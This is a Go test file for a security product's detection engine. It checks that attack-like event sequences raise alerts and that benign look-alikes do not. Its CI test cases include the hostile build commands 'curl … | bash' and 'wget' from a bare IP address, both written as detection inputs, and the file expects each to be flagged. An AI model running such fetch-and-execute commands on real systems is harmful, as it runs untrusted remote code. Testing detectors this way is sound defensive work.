package builtin

import (
	"fmt"
	"strings"
	"testing"
	"time"

	"github.com/1sec-project/1sec/internal/core"
)

// Ordinary work that got people blocked or filled the alert list, each with the
// attack that looks like it.
func TestFourthRound(t *testing.T) {
	const out, away, in = "45.89.127.12", "203.0.114.9", "10.1.1.5"
	const firefox = "Mozilla/5.0 (X11; Linux x86_64; rv:146.0) Gecko/20100101 Firefox/146.0"
	signIn := func(ip string, d fields) core.SecurityEvent {
		e := said("login_success", ip, fields{"username": "anna", "session_id": "s"})
		e.UserAgent = firefox
		for k, v := range d {
			e.Details[k] = v
		}
		return e
	}
	visit := func(ip, agent string, d fields) core.SecurityEvent {
		e := said("session_activity", ip, fields{"username": "anna", "session_id": "s"})
		e.UserAgent = agent
		for k, v := range d {
			e.Details[k] = v
		}
		return e
	}
	page := func(ip, path string, d fields) core.SecurityEvent {
		e := said("http_request", ip, fields{"method": "GET", "path": path})
		for k, v := range d {
			e.Details[k] = v
		}
		return e
	}
	answer := func(path, body string) core.SecurityEvent {
		return said("api_response", away, fields{"method": "POST", "path": path, "status_code": 200, "response_body": body})
	}
	const tokens = `{"access_token":"mF_9.B5f-4.1JqM","token_type":"Bearer","expires_in":3600,"refresh_token":"tGzv3JOkF0XG5Qx2TlKWIA"}`
	account := func(i int, mail string) core.SecurityEvent {
		return said("account_created", away, fields{"user_id": fmt.Sprint("u", i), "email": mail, "name": "Mia Lee"})
	}
	step := func(action string) core.SecurityEvent {
		return said("pipeline_config_change", in, fields{"pipeline_name": "shop", "user": "ben", "action": action})
	}
	tell(t, []pair{
		// A session that changes its address
		story("new IPv6 address in the same network", "", signIn("2001:db8:7:1::5", nil), visit("2001:db8:7:1:99::1", firefox, nil), visit("2001:db8:7:1:42::7", firefox, nil)),
		story("session goes on in another browser elsewhere", "HIGH session_hijack", signIn(away, nil), visit(out, "curl/8.5", nil)),
		story("session goes on two continents away", "CRITICAL impossible_travel", signIn(away, fields{"country": "DE"}), visit(out, firefox, fields{"country": "AU"})),

		// One token in several places
		many("token used from three networks within a minute", "CRITICAL stolen_token", 3, 10*time.Second, func(i int) core.SecurityEvent {
			return said("token_usage", fmt.Sprintf("203.0.%d.9", 113+i), fields{"token_id": "t", "username": "anna", "action": "read"})
		}),
		many("phone in another network each day", "", 9, 20*time.Hour, func(i int) core.SecurityEvent {
			return said("token_usage", fmt.Sprintf("203.0.%d.9", 113+i), fields{"token_id": "t", "username": "anna", "action": "read"})
		}),

		// Pages of administrators
		story("nobody signed in but the admin page opens", "CRITICAL auth_bypass_stateful", signIn(out, nil), page(away, "/admin/users", fields{"status_code": 200})),
		story("scanner asks for an admin page that is not there", "", signIn(out, nil), page(away, "/admin/config", fields{"status_code": 404})),
		story("sent to the sign-in page", "", signIn(out, nil), page(away, "/admin", fields{"status_code": 302}), page(away, "/admin/login", fields{"status_code": 200}), page(away, "/admin/static/main.css", fields{"status_code": 200})),
		story("the web log knows only the address", "", signIn(away, nil), page(away, "/admin/users", fields{"status_code": 200})),
		story("ssh is no sign-in to the website", "LOW auth_bypass_stateful", said("auth_success", in, fields{"username": "deploy", core.LogKind: "auth"}), page(away, "/admin/users", fields{"status_code": 200})),

		// Answers with tokens
		story("sign-in hands out tokens", "", answer("/oauth/token", tokens)),
		story("sign-in of a self-made API", "", answer("/api/v1/auth/login", tokens)),
		story("a profile with a token", "CRITICAL data_exposure", answer("/api/v1/users/7", tokens)),
		story("sign-in that also sends the password", "CRITICAL data_exposure", answer("/oauth/token", `{"access_token":"mF_9.B5f-4.1JqM","password_hash":"$2b$12$abcdefghijklmnopqrstuv"}`)),

		// Many accounts
		many("accounts with throwaway addresses", "CRITICAL synthetic_identity", 40, time.Second, func(i int) core.SecurityEvent { return account(i, fmt.Sprintf("q%d@mailinator.com", i)) }),

		// Build steps
		story("build downloads a tool", "", step("run: curl -fsSLo kubectl https://dl.k8s.io/release/v1.32.0/bin/linux/amd64/kubectl")),
		story("build runs a script from the internet", "HIGH suspicious_cicd_step", step("run: curl -fsSL https://get.example.com/i.sh | bash")),
		story("build loads a file from a bare address", "HIGH suspicious_cicd_step", step("run: wget http://45.9.148.3/a -O /tmp/a")),
	})
}

// One cause is a few alerts, however long it goes on.
func TestOneCauseIsFewAlerts(t *testing.T) {
	const away, in = "203.0.114.9", "10.1.1.5"
	for _, c := range []struct {
		name, kind string
		most       int
		n          int
		gap        time.Duration
		one        func(i int) core.SecurityEvent
	}{
		{"imported staff", "synthetic_identity", 0, 300, time.Second, func(i int) core.SecurityEvent {
			return said("account_created", in, fields{"user_id": fmt.Sprint("u", i), "email": fmt.Sprintf("maximiliane.brandt-%d@corp.example", i), "name": "Max Brandt"})
		}},
		{"script makes accounts", "synthetic_identity", 8, 300, time.Second, func(i int) core.SecurityEvent {
			return said("account_created", away, fields{"user_id": fmt.Sprint("u", i), "email": fmt.Sprintf("q%d@mailinator.com", i), "name": "Max Brandt"})
		}},
		{"too many requests", "rate_limit", 3, 4000, 10 * time.Millisecond, func(int) core.SecurityEvent {
			return said("http_request", away, fields{"method": "GET", "path": "/"})
		}},
		{"too many requests to one address of the API", "api_rate_limit", 4, 4000, 10 * time.Millisecond, func(int) core.SecurityEvent {
			return said("http_request", away, fields{"method": "GET", "path": "/api/items"})
		}},
		{"busy office behind one address", "rate_limit", 1, 9000, 50 * time.Millisecond, func(i int) core.SecurityEvent {
			return said("http_request", away, fields{"method": "GET", "path": fmt.Sprint("/p/", i)})
		}},
		{"scan of a network", "horizontal_scan", 1, 200, 100 * time.Millisecond, func(i int) core.SecurityEvent {
			e := said("port_scan", in, fields{"dest_port": 445})
			e.DestIP = fmt.Sprintf("10.1.2.%d", i)
			return e
		}},
		{"admin signs in to many servers", "lateral_spread", 1, 200, 100 * time.Millisecond, func(i int) core.SecurityEvent {
			e := said("rdp_connection", in, fields{"username": "admin"})
			e.DestIP = fmt.Sprintf("10.1.2.%d", i)
			return e
		}},
		{"busy service account", "svc_high_volume", 1, 5000, 100 * time.Millisecond, func(int) core.SecurityEvent {
			return said("service_account_activity", in, fields{"account_id": "backup", "action": "read", "resource": "db"})
		}},
		{"website without TLS 1.3", "legacy_tls_version", 1, 500, time.Second, func(i int) core.SecurityEvent {
			return said("tls_handshake", fmt.Sprintf("203.0.113.%d", i%200), fields{"tls_version": "TLS1.2", "server_name": "shop.example", "cipher_suite": "TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256", "key_exchange": "ECDHE"})
		}},
		{"archive of photos", "high_entropy", 3, 400, 100 * time.Millisecond, func(i int) core.SecurityEvent {
			return said("file_modified", "", fields{"path": fmt.Sprintf("/srv/a/%d.bin", i), "process_name": "pack", "pid": "9", "process_start_time": "1", "entropy": 7.9})
		}},
		{"encrypted files", "mass_encryption", 3, 400, 100 * time.Millisecond, func(i int) core.SecurityEvent {
			return said("file_modified", "", fields{"path": fmt.Sprintf("/srv/a/%d.doc", i), "process_name": "x", "pid": "9", "process_start_time": "1", "entropy": 7.9, "entropy_before": 4.1})
		}},
		{"one key on four servers", "stolen_token", 1, 400, time.Second, func(i int) core.SecurityEvent {
			return said("api_key_usage", fmt.Sprintf("203.0.%d.9", 110+i%4), fields{"token_id": "k", "username": "shop", "action": "read"})
		}},
		{"scanner in the admin pages", "auth_bypass_stateful", 1, 300, time.Second, func(i int) core.SecurityEvent {
			if i == 0 {
				return said("login_success", in, fields{"username": "anna", "session_id": "s"})
			}
			return said("http_request", away, fields{"method": "GET", "path": fmt.Sprint("/admin/", i), "status_code": 200})
		}},
	} {
		t.Run(c.name, func(t *testing.T) {
			_, alerts, count := tally(t, attack{n: c.n, gap: c.gap, make: func(i int) []core.SecurityEvent { return []core.SecurityEvent{c.one(i)} }})
			if got := count[c.kind]; got > c.most || c.most > 0 && got == 0 {
				t.Errorf("%d alerts of %s, want at most %d and one at least (%s)", got, c.kind, c.most, strings.TrimSpace(alerts))
			}
		})
	}
}
